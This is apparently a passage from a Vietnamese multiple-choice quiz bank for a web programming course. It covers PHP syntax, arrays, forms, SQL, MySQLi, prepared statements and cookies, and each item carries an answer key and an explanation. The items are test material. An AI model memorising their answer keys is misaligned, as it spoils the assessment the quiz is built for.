   "why": "Trong PHP, `+` **luôn là cộng số**, chuỗi số được đổi sang số. Nối chuỗi dùng dấu chấm: `\"15\" . 27` = `1527`.\n**Khác JS:** `\"15\" + 27` trong JS là `\"1527\"`.",
   "lo": "L.O.2.1"
  },
  {
   "section": "5.1 Cú pháp PHP, Biến & Kiểu dữ liệu",
   "q": "`$n = 5; echo 'Có $n mục';` in ra gì?",
   "options": [
    "`Có 5 mục`",
    "`Có $n mục`",
    "`Có  mục`",
    "Lỗi cú pháp"
   ],
   "key": [
    1
   ],
   "source": "Chương 4, slide 38–40",
   "why": "**Nháy đơn** in nguyên văn. **Nháy kép** thay biến và hiểu `\\n`. Muốn in 5: `\"Có $n mục\"` hoặc `'Có ' . $n . ' mục'`.",
   "lo": "L.O.2.1"
  },
  {
   "section": "5.1 Cú pháp PHP, Biến & Kiểu dữ liệu",
   "q": "Toán tử nào nối thêm chuỗi vào cuối biến `$s`?",
   "options": [
    "`$s .= \"abc\";`",
    "`$s += \"abc\";`",
    "`$s =. \"abc\";`",
    "`$s && \"abc\";`"
   ],
   "key": [
    0
   ],
   "source": "Chương 4, slide 43",
   "why": "`.=` là viết gọn của `$s = $s . \"abc\"`. Dùng `+=` thì PHP cố cộng số.",
   "lo": "L.O.2.1"
  },
  {
   "section": "5.1 Cú pháp PHP, Biến & Kiểu dữ liệu",
   "q": "Cú pháp heredoc `<<<_END ... _END;` có đặc điểm gì?",
   "options": [
    "Là chuỗi nhiều dòng, không thay giá trị biến",
    "Là chú thích nhiều dòng",
    "Là chuỗi nhiều dòng, thay giá trị biến, dùng nháy đơn và nháy kép thoải mái bên trong",
    "Là cách nhúng tệp HTML bên ngoài"
   ],
   "key": [
    2
   ],
   "source": "Chương 4, slide 49–52",
   "why": "Tiện để in một khối HTML dài có chèn biến. Theo slide, nhãn đóng `_END;` phải đứng đầu dòng và một mình trên dòng đó.",
   "lo": "L.O.2.1"
  },
  {
   "section": "5.1 Cú pháp PHP, Biến & Kiểu dữ liệu",
   "q": "`var_dump(0 == \"a\");` in ra gì trong PHP 8?",
   "options": [
    "`bool(true)`",
    "`int(0)`",
    "Lỗi",
    "`bool(false)`"
   ],
   "key": [
    3
   ],
   "source": "Kiểu dữ liệu PHP",
   "why": "PHP 8 đổi cách so sánh số với chuỗi **không phải số**: đổi số thành chuỗi rồi so, `\"0\"` khác `\"a\"`. Trong PHP 7, kết quả là `true`. Vì vậy nên dùng `===`.",
   "lo": "L.O.2.1"
  },
  {
   "section": "5.1 Cú pháp PHP, Biến & Kiểu dữ liệu",
   "q": "Cho `$x = 10; $y = 7;`. Lệnh nào in đúng dòng `10 % 7 = 3`?",
   "options": [
    "`echo '$x % $y = ' . ($x % $y);`",
    "`echo \"$x % $y = $x % $y\";`",
    "`echo $x % $y = 3;`",
    "`echo \"$x % $y = \" . ($x % $y);`"
   ],
   "key": [
    3
   ],
   "source": "Lab 03, phần 1 bài 1",
   "why": "Biến trong nháy kép được thay, nhưng **phép tính trong chuỗi thì không chạy**. Phải đưa phép tính ra ngoài và nối bằng dấu chấm.",
   "lo": "L.O.2.1"
  },
  {
   "section": "5.1 Cú pháp PHP, Biến & Kiểu dữ liệu",
   "q": "Gọi hàm với `$n = 12`. In ra gì?\n```php\nfunction msg($n) {\n  switch ($n % 5) {\n    case 0: echo \"Hello\"; break;\n    case 1: echo \"How are you?\"; break;\n    case 2: echo \"I'm doing well, thank you\"; break;\n    case 3: echo \"See you later\"; break;\n    case 4: echo \"Good-bye\"; break;\n  }\n}\n```",
   "options": [
    "How are you?",
    "I'm doing well, thank you",
    "See you later",
    "Hello"
   ],
   "key": [
    1
   ],
   "source": "Lab 03, phần 1 bài 2",
   "why": "12 chia 5 dư **2** nên vào `case 2`. Nếu quên `break` thì in luôn cả các case phía sau.",
   "lo": "L.O.2.1"
  },
  {
   "section": "5.1 Cú pháp PHP, Biến & Kiểu dữ liệu",
   "q": "Vòng lặp nào in đúng các số lẻ từ 0 đến 100?",
   "options": [
    "`for ($i = 0; $i <= 100; $i += 2) echo $i . \" \";`",
    "`for ($i = 1; $i <= 100; $i++) if ($i % 2 == 0) echo $i . \" \";`",
    "`for ($i = 1; $i <= 100; $i += 2) echo $i . \" \";`",
    "`while ($i <= 100) { $i = 1; echo $i; $i += 2; }`"
   ],
   "key": [
    2
   ],
   "source": "Lab 03, phần 1 bài 3",
   "why": "Bắt đầu từ 1 và tăng 2 thì luôn lẻ. Bắt đầu từ 0 ra số chẵn. Phương án cuối gán lại `$i = 1` mỗi vòng nên lặp vô hạn.",
   "lo": "L.O.2.1"
  },
  {
   "section": "5.1 Cú pháp PHP, Biến & Kiểu dữ liệu",
   "q": "Trong bảng nhân 7×7 dùng hai vòng lặp lồng nhau, thẻ `<tr>` đặt ở đâu?",
   "options": [
    "Trong vòng lặp ngoài, bao quanh vòng lặp trong",
    "Trong vòng lặp trong",
    "Ngoài cả hai vòng lặp",
    "Chỉ in một lần sau vòng lặp trong"
   ],
   "key": [
    0
   ],
   "source": "Lab 03, phần 1 bài 4",
   "why": "Vòng ngoài = **hàng** (`<tr>`), vòng trong = **cột** (`<td>`):\n```php\nfor ($i = 1; $i <= 7; $i++) {\n  echo \"<tr>\";\n  for ($j = 1; $j <= 7; $j++) echo \"<td>\" . $i * $j . \"</td>\";\n  echo \"</tr>\";\n}\n```",
   "lo": "L.O.2.1"
  },
  {
   "section": "5.2 Mảng, Hàm & Nhúng tệp",
   "q": "Khóa của phần tử `\"C\"` là gì?\n```php\n$a = array();\n$a[2] = \"A\";\n$a[9] = \"B\";\n$a[] = \"C\";\n```",
   "options": [
    "3",
    "0",
    "10",
    "1"
   ],
   "key": [
    2
   ],
   "source": "Chương 4, slide 27–28",
   "why": "`$a[]` dùng khóa = **khóa số lớn nhất + 1** = 9 + 1 = 10. Mảng có 3 phần tử, `count($a)` = 3.\n**Khác JS:** `length` của JS là 11, còn `count` của PHP đếm phần tử thật.",
   "lo": "L.O.2.1"
  },
  {
   "section": "5.2 Mảng, Hàm & Nhúng tệp",
   "q": "`foreach ($stuff as $k => $v)` thì `$k` và `$v` là gì?",
   "options": [
    "`$k` là giá trị, `$v` là khóa",
    "`$k` là số thứ tự, `$v` là khóa",
    "Cả hai đều là giá trị",
    "`$k` là khóa, `$v` là giá trị"
   ],
   "key": [
    3
   ],
   "source": "Chương 4, slide 36",
   "why": "Viết ngắn `foreach ($stuff as $v)` chỉ lấy giá trị. Thứ tự luôn là **mảng as khóa => giá trị**.",
   "lo": "L.O.2.1"
  },
  {
   "section": "5.2 Mảng, Hàm & Nhúng tệp",
   "q": "`explode(\",\", \"a,b,c\")` và `implode(\"-\", [\"a\",\"b\",\"c\"])` lần lượt trả về gì?",
   "options": [
    "Mảng `[\"a\",\"b\",\"c\"]` và chuỗi `\"a-b-c\"`",
    "Chuỗi `\"a-b-c\"` và mảng `[\"a\",\"b\",\"c\"]`",
    "Chuỗi `\"abc\"` và chuỗi `\"a-b-c\"`",
    "Mảng `[\"a,b,c\"]` và mảng `[\"a-b-c\"]`"
   ],
   "key": [
    0
   ],
   "source": "Hàm chuỗi",
   "why": "**explode** = nổ chuỗi thành mảng. **implode** = gộp mảng thành chuỗi. Trong JS là `split` và `join`.",
   "lo": "L.O.2.1"
  },
  {
   "section": "5.2 Mảng, Hàm & Nhúng tệp",
   "q": "`$t = [\"A\",\"B\",\"C\"]; array_splice($t, 1, 1);` thì `$t` còn gì?",
   "options": [
    "`[\"A\",\"C\"]` với khóa 0 và 2",
    "`[\"A\",\"C\"]` với khóa 0 và 1",
    "`[\"B\"]`",
    "`[\"A\",\"B\"]`"
   ],
   "key": [
    1
   ],
   "source": "Lab 03, phần 1 bài 5",
   "why": "`array_splice(mảng, vị trí, số phần tử)` xóa và **đánh lại chỉ số**. `unset($t[1])` cũng xóa nhưng khóa còn 0 và 2.",
   "lo": "L.O.2.1"
  },
  {
   "section": "5.2 Mảng, Hàm & Nhúng tệp",
   "q": "Hàm nào ghi cả chuỗi vào tệp, tệp chưa có thì tạo mới?",
   "options": [
    "`file_get_contents()`",
    "`file_exists()`",
    "`fread()`",
    "`file_put_contents()`"
   ],
   "key": [
    3
   ],
   "source": "Lab 03, phần 1 bài 5",
   "why": "• `file_get_contents(tệp)`: đọc hết thành chuỗi.\n• `file_put_contents(tệp, chuỗi)`: ghi **đè**. Thêm `FILE_APPEND` để ghi nối.\n• `file_exists(tệp)`: kiểm tra có tệp không.",
   "lo": "L.O.2.1"
  },
  {
   "section": "5.2 Mảng, Hàm & Nhúng tệp",
   "q": "`index.php` chạy đoạn sau, `file.php` chỉ có lệnh `echo \"X\";`. In ra gì?\n```php\ninclude_once('file.php');\necho \"test\";\ninclude('file.php');\ninclude_once('file.php');\n```",
   "options": [
    "`XtestXX`",
    "`XtestX`",
    "`testX`",
    "`Xtest`"
   ],
   "key": [
    1
   ],
   "source": "Chương 5, slide 15",
   "why": "1. `include_once` lần đầu: in X.\n2. In test.\n3. `include` **luôn** nạp: in X.\n4. `include_once`: đã nạp rồi nên bỏ qua.",
   "lo": "L.O.2.3"
  },
  {
   "section": "5.2 Mảng, Hàm & Nhúng tệp",
   "q": "Vì sao nên để thông tin kết nối CSDL trong một tệp riêng rồi `require_once`?",
   "options": [
    "Đổi thông tin chỉ sửa một chỗ, và có thể đặt tệp ngoài thư mục web",
    "Vì PHP chỉ cho kết nối từ tệp riêng",
    "Vì như vậy truy vấn chạy nhanh hơn",
    "Vì `require_once` tự mã hóa mật khẩu"
   ],
   "key": [
    0
   ],
   "source": "Chương 5, slide 12",
   "why": "Đây là cách tổ chức mã giúp **tái sử dụng** và dễ bảo trì. Dùng `require` vì không có kết nối thì trang không chạy được.",
   "lo": "L.O.2.3"
  },
  {
   "section": "5.2 Mảng, Hàm & Nhúng tệp",
   "q": "Sau đoạn mã, `$a` bằng bao nhiêu?\n```php\nfunction f(&$x) { $x++; }\n$a = 5;\nf($a);\n```",
   "options": [
    "5",
    "1",
    "6",
    "Lỗi"
   ],
   "key": [
    2
   ],
   "source": "Hàm PHP",
   "why": "Dấu `&` là truyền **tham chiếu**, hàm sửa thẳng biến gốc. Không có `&` thì `$a` vẫn là 5.",
   "lo": "L.O.2.1"
  },
  {
   "section": "5.3 Xử lý Form & Superglobals",
   "q": "Form dùng `method=\"post\"`, có ô `name=\"age\"`. Lấy giá trị bằng cách nào?",
   "options": [
    "`$_GET[\"age\"]`",
    "`$age`",
    "`$_FORM[\"age\"]`",
    "`$_POST[\"age\"]`"
   ],
   "key": [
    3
   ],
   "source": "Chương 4, slide 55–56",
   "why": "Phương thức nào thì mảng đó. `$_REQUEST` nhận cả hai nhưng không rõ nguồn, nên hạn chế dùng. Không có `$_FORM`.",
   "lo": "L.O.2.2"
  },
  {
   "section": "5.3 Xử lý Form & Superglobals",
   "q": "Cách nào kiểm tra trang được mở do người dùng **gửi form** POST?",
   "options": [
    "`if ($_POST == true)`",
    "`if ($_SERVER[\"PHP_SELF\"] == \"POST\")`",
    "`if ($_SERVER[\"REQUEST_METHOD\"] == \"POST\")`",
    "`if (method == \"post\")`"
   ],
   "key": [
    2
   ],
   "source": "Xử lý form",
   "why": "Hoặc `if (isset($_POST[\"submit\"]))` khi nút có `name=\"submit\"`. Nhờ vậy một tệp vừa hiện form, vừa xử lý.",
   "lo": "L.O.2.2"
  },
  {
   "section": "5.3 Xử lý Form & Superglobals",
   "q": "Sau khi báo lỗi, làm sao giữ lại tên người dùng đã nhập, vừa an toàn?",
   "options": [
    "`value=\"<?= htmlspecialchars($_POST['ten'] ?? '') ?>\"`",
    "`value=\"$_POST['ten']\"`",
    "`value=\"<?= $_POST['ten'] ?>\"`",
    "`placeholder=\"<?php ten ?>\"`"
   ],
   "key": [
    0
   ],
   "source": "Xử lý form",
   "why": "• `<?= ... ?>` là viết gọn của `<?php echo ... ?>`.\n• `?? ''` tránh cảnh báo khi mở trang lần đầu.\n• `htmlspecialchars` chống XSS và không vỡ thuộc tính khi tên có dấu nháy.\nĐề HK191 câu 6c hỏi đúng việc này.",
   "lo": "L.O.2.2"
  },
  {
   "section": "5.3 Xử lý Form & Superglobals",
   "q": "Hàm PHP nào kiểm tra định dạng email gọn nhất?",
   "options": [
    "`is_email($email)`",
    "`filter_var($email, FILTER_VALIDATE_EMAIL)`",
    "`strlen($email, \"@\")`",
    "`isset($email)`"
   ],
   "key": [
    1
   ],
   "source": "Lab 03, phần 1 bài 7",
   "why": "Trả về chính email nếu hợp lệ, `false` nếu sai. Đáp án đề HK221 câu 6 dùng hàm này. PHP thuần không có `is_email` (đó là hàm của WordPress).",
   "lo": "L.O.2.2"
  },
  {
   "section": "5.3 Xử lý Form & Superglobals",
   "q": "Kiểm tra tên dài từ 2 đến 30 ký tự, có thể có dấu tiếng Việt. Dùng gì?",
   "options": [
    "`strlen($ten) >= 2 || strlen($ten) <= 30`",
    "`mb_strlen($ten) >= 2 && mb_strlen($ten) <= 30`",
    "`count($ten) >= 2 && count($ten) <= 30`",
    "`$ten >= 2 && $ten <= 30`"
   ],
   "key": [
    1
   ],
   "source": "Lab 03, phần 1 bài 7",
   "why": "`strlen` đếm **byte**, chữ \"ế\" chiếm 3 byte. `mb_strlen` đếm ký tự. Nối hai điều kiện phải dùng **&&**; dùng `||` thì chuỗi nào cũng đúng.\nKhi thi, viết `strlen` cũng thường được chấp nhận (đáp án các năm trước dùng `strlen`).",
   "lo": "L.O.2.2"
  },
  {
   "section": "5.3 Xử lý Form & Superglobals",
   "q": "Hàm nào chuyển tệp vừa tải lên từ thư mục tạm về thư mục của trang?",
   "options": [
    "`move_uploaded_file($_FILES[\"anh\"][\"tmp_name\"], $dich)`",
    "`copy($_POST[\"anh\"], $dich)`",
    "`file_get_contents($_FILES[\"anh\"][\"name\"])`",
    "`rename($_FILES[\"anh\"][\"name\"], $dich)`"
   ],
   "key": [
    0
   ],
   "source": "Upload tệp",
   "why": "`$_FILES[\"anh\"]` có: `name` (tên gốc), `tmp_name` (đường dẫn tạm trên server), `size`, `type`, `error`. Tệp tạm bị xóa khi script kết thúc nên phải chuyển đi.",
   "lo": "L.O.2.2"
  },
  {
   "section": "6.1 SQL cơ bản & Truy vấn đa bảng",
   "q": "Lệnh nào tạo bảng `products` có khóa chính tự tăng?",
   "options": [
    "`CREATE TABLE products (INT id AUTO_INCREMENT, VARCHAR(40) name);`",
    "`NEW TABLE products (id INT PRIMARY KEY, name VARCHAR(40));`",
    "`CREATE TABLE products (id INT AUTO_INCREMENT PRIMARY KEY, name VARCHAR(40) NOT NULL);`",
    "`CREATE products TABLE (id AUTO PRIMARY, name TEXT);`"
   ],
   "key": [
    2
   ],
   "source": "Chương 5, slide 47",
   "why": "• `PRIMARY KEY`: định danh duy nhất mỗi dòng.\n• `AUTO_INCREMENT`: tự tăng khi thêm dòng.\n• `NOT NULL`: bắt buộc có giá trị.",
   "lo": "L.O.3.1"
  },
  {
   "section": "6.1 SQL cơ bản & Truy vấn đa bảng",
   "q": "Một khách có nhiều đơn hàng, mỗi đơn thuộc một khách. Đặt khóa ngoại ở đâu?",
   "options": [
    "`order_id` trong bảng `customers`",
    "Cả hai bảng đều cần khóa ngoại",
    "Không cần khóa ngoại",
    "`customer_id` trong bảng `orders`"
   ],
   "key": [
    3
   ],
   "source": "Thiết kế CSDL",
   "why": "Quan hệ 1–N: khóa ngoại nằm ở **phía nhiều**. Nếu đặt `order_id` trong `customers` thì mỗi khách chỉ có một đơn.",
   "lo": "L.O.3.1"
  },
  {
   "section": "6.1 SQL cơ bản & Truy vấn đa bảng",
   "q": "Một đơn hàng có nhiều sản phẩm, một sản phẩm nằm trong nhiều đơn. Thiết kế nào đúng?",
   "options": [
    "Thêm cột `product_id` vào `orders`",
    "Thêm cột `order_id` vào `products`",
    "Lưu danh sách id sản phẩm thành chuỗi \"1,2,3\" trong `orders`",
    "Thêm bảng `order_items(order_id, product_id, quantity)`"
   ],
   "key": [
    3
   ],
   "source": "Thiết kế CSDL",
   "why": "Quan hệ N–N cần **bảng trung gian** chứa hai khóa ngoại. Cột riêng của mối quan hệ (số lượng, giá lúc mua) cũng nằm ở đây. Lưu chuỗi thì không JOIN và không tìm kiếm tốt được.",
   "lo": "L.O.3.1"
  },
  {
   "section": "6.1 SQL cơ bản & Truy vấn đa bảng",
   "q": "Kiểu dữ liệu nào hợp nhất cho cột giá tiền cần chính xác?",
   "options": [
    "`DECIMAL(10,2)`",
    "`FLOAT`",
    "`VARCHAR(20)`",
    "`BOOLEAN`"
   ],
   "key": [
    0
   ],
   "source": "Thiết kế CSDL",
   "why": "`FLOAT` lưu gần đúng nên có thể sai lệch nhỏ khi cộng. `DECIMAL(10,2)` lưu chính xác, 10 chữ số trong đó 2 số thập phân. Lưu chuỗi thì so sánh lớn nhỏ sai: \"9\" > \"10\".",
   "lo": "L.O.3.1"
  },
  {
   "section": "6.1 SQL cơ bản & Truy vấn đa bảng",
   "q": "Cột mật khẩu lưu kết quả `password_hash()` nên khai báo thế nào?",
   "options": [
    "`VARCHAR(20)`",
    "`INT`",
    "`VARCHAR(255)`",
    "`CHAR(8)`"
   ],
   "key": [
    2
   ],
   "source": "Thiết kế CSDL",
   "why": "Chuỗi băm bcrypt dài 60 ký tự, thuật toán khác có thể dài hơn. Cột quá ngắn sẽ cắt mất chuỗi băm, khiến không ai đăng nhập được.",
   "lo": "L.O.3.1"
  },
  {
   "section": "6.1 SQL cơ bản & Truy vấn đa bảng",
   "q": "Lệnh nào xóa **mọi dòng** của bảng `friends` nhưng giữ lại bảng?",
   "options": [
    "`DROP TABLE friends;`",
    "`DELETE FROM friends;`",
    "`DELETE * FROM friends;`",
    "`REMOVE FROM friends;`"
   ],
   "key": [
    1
   ],
   "source": "Chương 5, slide 20–22",
   "why": "• `DELETE FROM bảng` không có `WHERE`: xóa hết dòng.\n• `DROP TABLE`: xóa **cả bảng**.\nSQL không có `DELETE *`.",
   "lo": "L.O.3.2"
  },
  {
   "section": "6.1 SQL cơ bản & Truy vấn đa bảng",
   "q": "Lệnh INSERT nào đúng?",
   "options": [
    "`INSERT INTO products (name, price) VALUES ('Bút', 5000);`",
    "`INSERT products SET VALUES ('Bút', 5000);`",
    "`INSERT INTO products VALUES (name = 'Bút', price = 5000);`",
    "`ADD INTO products (name, price) VALUES ('Bút', 5000);`"
   ],
   "key": [
    0
   ],
   "source": "SQL",
   "why": "Ghi rõ tên cột để không phụ thuộc thứ tự cột và bỏ qua được `id` tự tăng. Chuỗi trong nháy đơn, số thì không cần.",
   "lo": "L.O.3.2"
  },
  {
   "section": "6.1 SQL cơ bản & Truy vấn đa bảng",
   "q": "Tìm 5 sản phẩm giá cao nhất. Câu nào đúng?",
   "options": [
    "`SELECT * FROM products ORDER BY price LIMIT 5;`",
    "`SELECT * FROM products LIMIT 5 ORDER BY price DESC;`",
    "`SELECT * FROM products ORDER BY price DESC LIMIT 5;`",
    "`SELECT TOP 5 * FROM products SORT BY price;`"
   ],
   "key": [
    2
   ],
   "source": "SQL",
   "why": "`DESC` là giảm dần, mặc định là `ASC` tăng dần. Thứ tự mệnh đề: `SELECT → FROM → WHERE → GROUP BY → HAVING → ORDER BY → LIMIT`.",
   "lo": "L.O.3.2"
  },
  {
   "section": "6.1 SQL cơ bản & Truy vấn đa bảng",
   "q": "Bảng `products` có `category_id`. Câu nào lấy tên sản phẩm kèm tên danh mục?",
   "options": [
    "`SELECT p.name, c.name FROM products p JOIN categories c;`",
    "`SELECT name FROM products, categories WHERE id = id;`",
    "`SELECT p.name FROM products p UNION categories c;`",
    "`SELECT p.name, c.name FROM products p JOIN categories c ON p.category_id = c.id;`"
   ],
   "key": [
    3
   ],
   "source": "SQL",
   "why": "Điều kiện nối: **khóa ngoại = khóa chính**. Thiếu `ON` thì MySQL ghép mọi dòng với mọi dòng (tích Descartes).",
   "lo": "L.O.3.2"
  },
  {
   "section": "6.1 SQL cơ bản & Truy vấn đa bảng",
   "q": "Đếm số sản phẩm của mỗi danh mục, chỉ lấy danh mục có hơn 10 sản phẩm:",
   "options": [
    "`SELECT category_id, COUNT(*) FROM products WHERE COUNT(*) > 10 GROUP BY category_id;`",
    "`SELECT category_id, COUNT(*) FROM products GROUP BY category_id HAVING COUNT(*) > 10;`",
    "`SELECT category_id, SUM(*) FROM products GROUP BY category_id;`",
    "`SELECT COUNT(category_id) > 10 FROM products;`"
   ],
   "key": [
    1
   ],
   "source": "SQL",
   "why": "`WHERE` lọc **trước** khi gom nhóm nên không dùng được `COUNT`. `HAVING` lọc **sau** khi gom nhóm.",
   "lo": "L.O.3.2"
  },
  {
   "section": "6.2 Kết nối PHP với MySQLi",
   "q": "Thứ tự tham số của `mysqli_connect` là gì?",
   "options": [
    "user, password, host, database",
    "database, host, user, password",
    "host, database, user, password",
    "host, user, password, database"
   ],
   "key": [
    3
   ],
   "source": "Chương 5, slide 6",
   "why": "`mysqli_connect(\"localhost\", \"root\", \"\", \"shop\")`. XAMPP mặc định: user `root`, mật khẩu rỗng. Tham số database có thể bỏ, khi đó chọn sau bằng `mysqli_select_db`.",
   "lo": "L.O.3.3"
  },
  {
   "section": "6.2 Kết nối PHP với MySQLi",
   "q": "Kết nối thất bại. Cách báo lỗi nào đúng?",
   "options": [
    "`if (!$conn) die(\"Lỗi: \" . mysqli_connect_error());`",
    "`if (!$conn) die(\"Lỗi: \" . mysqli_error($conn));`",
    "`if (!$conn) echo $conn->num_rows;`",
    "`if ($conn) die(\"Lỗi kết nối\");`"
   ],
   "key": [
    0
   ],
   "source": "Chương 5",
   "why": "Khi kết nối thất bại thì `$conn` là `false`, không truyền vào `mysqli_error($conn)` được. Hàm `mysqli_connect_error()` **không cần tham số**.\nSlide dùng `mysqli_error($link)` ở chỗ này, nhưng cách đúng là `mysqli_connect_error()`.",
   "lo": "L.O.3.3"
  },
  {
   "section": "6.2 Kết nối PHP với MySQLi",
   "q": "Vòng lặp nào duyệt đúng **mọi** dòng kết quả?",
   "options": [
    "`if ($row = mysqli_fetch_assoc($result)) { echo $row[\"name\"]; }`",
    "`while ($row == mysqli_fetch_assoc($result)) { echo $row[\"name\"]; }`",
    "`while ($row = mysqli_fetch_assoc($result)) { echo $row[\"name\"]; }`",
    "`foreach (mysqli_fetch_assoc($result) as $row) { echo $row[\"name\"]; }`"
   ],
   "key": [
    2
   ],
   "source": "Chương 5, slide 24–25",
   "why": "Mỗi lần gọi `mysqli_fetch_assoc` lấy **một dòng** và chuyển sang dòng sau; hết dòng thì trả về `null`, vòng lặp dừng. Dùng dấu `=` (gán), không phải `==`.",
   "lo": "L.O.3.3"
  },
  {
   "section": "6.2 Kết nối PHP với MySQLi",
   "q": "Vì sao đoạn này chỉ in dòng đầu tiên, lặp vô hạn?\n```php\n$row = mysqli_fetch_row($result);\ndo {\n  echo $row[0];\n} while ($row);\n```",
   "options": [
    "Vì `do…while` luôn lặp vô hạn",
    "Vì không gọi lại `mysqli_fetch_row` trong vòng lặp nên `$row` không đổi",
    "Vì phải dùng `$row[\"0\"]`",
    "Vì thiếu `mysqli_close`"
   ],
   "key": [
    1
   ],
   "source": "Chương 5",
   "why": "Phải lấy dòng mới ở cuối mỗi vòng: `$row = mysqli_fetch_row($result);`. Cách gọn: `while ($row = mysqli_fetch_row($result))`.",
   "lo": "L.O.3.3"
  },
  {
   "section": "6.2 Kết nối PHP với MySQLi",
   "q": "Truy vấn trả về `false`. Hàm nào cho biết lý do bằng chữ?",
   "options": [
    "`mysqli_errno($conn)`",
    "`mysqli_info($conn)`",
    "`mysqli_num_rows($conn)`",
    "`mysqli_error($conn)`"
   ],
   "key": [
    3
   ],
   "source": "Chương 5, slide 11",
   "why": "• `mysqli_error`: **nội dung** lỗi.\n• `mysqli_errno`: **mã số** lỗi (0 là không lỗi).",
   "lo": "L.O.3.3"
  },
  {
   "section": "6.2 Kết nối PHP với MySQLi",
   "q": "Lấy `id` của dòng vừa INSERT bằng cách nào?",
   "options": [
    "`mysqli_num_rows($conn)`",
    "`mysqli_insert_id($conn)`",
    "`mysqli_fetch_id($result)`",
    "`SELECT LAST(id)`"
   ],
   "key": [
    1
   ],
   "source": "MySQLi",
   "why": "Dùng khi thêm đơn hàng rồi thêm các dòng chi tiết cần `order_id`. Dạng đối tượng: `$conn->insert_id`.",
   "lo": "L.O.3.3"
  },
  {
   "section": "6.2 Kết nối PHP với MySQLi",
   "q": "Dữ liệu tiếng Việt hiện thành dấu `?`. Dòng nào thường khắc phục được?",
   "options": [
    "`mysqli_set_charset($conn, \"utf8mb4\");`",
    "`mysqli_query($conn, \"SET LANGUAGE vietnamese\");`",
    "`header(\"Location: utf8\");`",
    "`mysqli_close($conn);`"
   ],
   "key": [
    0
   ],
   "source": "Tiếng Việt trong MySQL",
   "why": "Kết nối, bảng và trang HTML phải cùng bảng mã UTF-8. Đáp án đề các năm dùng `mysqli_query($conn, \"set names 'utf8'\");`, cũng được.",
   "lo": "L.O.3.3"
  },
  {
   "section": "6.2 Kết nối PHP với MySQLi",
   "q": "Dòng nào kết nối MySQL bằng PDO?",
   "options": [
    "`$pdo = PDO_connect(\"localhost\", \"root\", \"\", \"shop\");`",
    "`$pdo = new PDO(\"localhost\", \"shop\", \"root\", \"\");`",
    "`$pdo = new PDO(\"mysql:host=localhost;dbname=shop\", \"root\", \"\");`",
    "`$pdo = new mysqli(\"mysql:shop\");`"
   ],
   "key": [
    2
   ],
   "source": "PDO",
   "why": "PDO dùng chuỗi **DSN**: `loại:host=...;dbname=...`. Nhờ vậy đổi sang hệ quản trị khác chỉ cần đổi DSN.",
   "lo": "L.O.3.3"
  },
  {
   "section": "6.3 Prepared Statements & Bảo mật truy vấn",
   "q": "Trong `bind_param(\"ssdi\", ...)`, bốn chữ cái có nghĩa gì?",
   "options": [
    "chuỗi, chuỗi, số thực, số nguyên",
    "chuỗi, chuỗi, ngày, số nguyên",
    "số nguyên, số nguyên, số thực, chuỗi",
    "chuỗi, chuỗi, số nguyên, số thực"
   ],
   "key": [
    0
   ],
   "source": "Prepared statement",
   "why": "**s** = string, **d** = double, **i** = integer, **b** = blob. Số chữ cái phải bằng số dấu `?` và số biến truyền vào.",
   "lo": "L.O.3.3"
  },
  {
   "section": "6.3 Prepared Statements & Bảo mật truy vấn",
   "q": "Thứ tự các bước đúng là gì?",
   "options": [
    "`bind_param` → `prepare` → `execute` → `get_result`",
    "`prepare` → `execute` → `bind_param` → `get_result`",
    "`execute` → `prepare` → `bind_param` → `get_result`",
    "`prepare` → `bind_param` → `execute` → `get_result`"
   ],
   "key": [
    3
   ],
   "source": "Prepared statement",
   "why": "Mẫu nên thuộc cho phần tự luận:\n```php\n$st = $conn->prepare(\"SELECT * FROM products WHERE id = ?\");\n$st->bind_param(\"i\", $id);\n$st->execute();\n$row = $st->get_result()->fetch_assoc();\n```",
   "lo": "L.O.3.3"
  },
  {
   "section": "6.3 Prepared Statements & Bảo mật truy vấn",
   "q": "Tìm sản phẩm có tên chứa từ khóa `$kw` bằng prepared statement. Cách nào đúng?",
   "options": [
    "`WHERE name LIKE '%?%'` với giá trị `$kw`",
    "`WHERE name LIKE ?` với giá trị `\"%$kw%\"`",
    "`WHERE name LIKE %?%` với giá trị `$kw`",
    "`WHERE name = ?` với giá trị `$kw`"
   ],
   "key": [
    1
   ],
   "source": "Prepared statement",
   "why": "Dấu `?` nằm trong nháy thì chỉ là ký tự thường, không phải chỗ điền. Hãy ghép `%` vào **giá trị**: `$like = \"%$kw%\";`.",
   "lo": "L.O.3.3"
  },
  {
   "section": "7.1 HTTP Cookies & Web Storage",
   "q": "`setcookie(\"user\", \"An\", time() + 3600*24*30);` tạo cookie sống bao lâu?",
   "options": [
    "30 giờ",
    "30 phút",
    "30 ngày",
    "Cho đến khi đóng trình duyệt"
   ],
   "key": [
    2
   ],
   "source": "Chương 7, slide 10",
   "why": "`time()` là số **giây** hiện tại. 3600 giây × 24 giờ × 30 = 30 ngày. Không có tham số thứ ba thì cookie mất khi đóng trình duyệt.",
   "lo": "L.O.2.2"
  },
  {
   "section": "7.1 HTTP Cookies & Web Storage",
   "q": "Lần đầu mở trang, đoạn mã sau in gì?\n```php\nsetcookie(\"ten\", \"An\", time() + 3600);\necho isset($_COOKIE[\"ten\"]) ? \"Có\" : \"Chưa\";\n```",
   "options": [
    "Có",
    "An",
    "Chưa",
    "Lỗi headers already sent"
   ],
   "key": [
    2
   ],
   "source": "Chương 7, slide 12",
   "why": "Cookie chỉ thấy được ở **lần tải sau**: `setcookie` mới gửi lệnh cho trình duyệt, còn `$_COOKIE` chứa những gì trình duyệt **đã gửi lên** trong request này. Tải lại thì in \"Có\".",
   "lo": "L.O.2.2"
  },
  {
   "section": "7.1 HTTP Cookies & Web Storage",
   "q": "Lỗi \"Cannot modify header information – headers already sent\" do đâu?",
   "options": [
    "Trình duyệt tắt cookie",
    "Đã xuất nội dung (HTML, khoảng trắng) trước khi gọi `setcookie()`, `header()` hoặc `session_start()`",
    "Tên cookie bị trùng",
    "Quên gọi `session_destroy()`"
   ],
   "key": [
    1
   ],
   "source": "Chương 7, slide 13–15",
   "why": "Header phải đi trước body. Cách sửa: đưa mã PHP xử lý lên **đầu tệp**, trước `<!DOCTYPE html>`, và không để dòng trống trước `<?php`.",
   "lo": "L.O.2.2"
  },
  {
   "section": "7.1 HTTP Cookies & Web Storage",
   "q": "Tham số `path` của cookie bằng `/phptest/` thì cookie dùng được ở đâu?",
   "options": [
    "Toàn bộ tên miền",
    "Chỉ tệp `phptest.php`",
    "Mọi tên miền con",
    "Thư mục `phptest` và các thư mục con của nó"
   ],
   "key": [
    3
   ],
   "source": "Chương 7, slide 7",
   "why": "Muốn dùng cho toàn trang thì đặt `path` là `/`. Tên miền con do tham số `domain` quyết định, ví dụ `.example.com`.",
